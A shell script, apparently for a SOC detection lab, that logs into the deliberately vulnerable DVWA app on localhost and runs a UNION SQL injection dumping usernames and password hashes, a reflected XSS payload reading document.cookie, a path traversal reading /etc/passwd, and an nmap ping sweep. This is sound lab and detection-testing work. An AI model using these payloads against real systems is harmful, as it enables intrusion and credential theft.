#!/bin/sh
# Authenticated DVWA attack run from Kali at security=low.
# Logs in first (most walkthroughs skip this and get HTTP 302s that detect nothing),
# then runs SQLi / XSS / path traversal and prints the real output.
set -e
B=http://localhost
J=$(mktemp)
tok() { curl -s -b "$J" -c "$J" "$1" | grep -o 'user_token[^>]*' | grep -o '[a-f0-9]\{32\}' | head -1; }

curl -s -o /dev/null -b "$J" -c "$J" \
  --data "username=admin&password=password&Login=Login&user_token=$(tok $B/login.php)" $B/login.php
curl -s -o /dev/null -b "$J" -c "$J" \
  --data "create_db=Create+%2F+Reset+Database&user_token=$(tok $B/setup.php)" $B/setup.php
sleep 2
curl -s -o /dev/null -b "$J" -c "$J" \
  --data "security=low&seclev_submit=Submit&user_token=$(tok $B/security.php)" $B/security.php

A="-s -b $J -A SOClab-curl"
echo "## SQL injection (UNION)"
curl $A -G --data-urlencode "id=1' UNION SELECT user, password FROM users-- -" --data Submit=Submit \
  $B/vulnerabilities/sqli/ | grep -oE 'First name: [a-z0-9]+<br />Surname: [a-f0-9]{32}' | sed 's#<br />#  #'
echo "## Reflected XSS"
curl $A -G --data-urlencode "name=<script>alert(document.cookie)</script>" \
  $B/vulnerabilities/xss_r/ | grep -o '<script>alert(document.cookie)</script>' | head -1
echo "## Path traversal / LFI"
curl $A "$B/vulnerabilities/fi/?page=../../../../../../etc/passwd" | grep -E '^(root|daemon|www-data):' | head -3
echo "## nmap host discovery"
nmap -sn 192.168.64.0/24 2>/dev/null | grep "Nmap scan report"
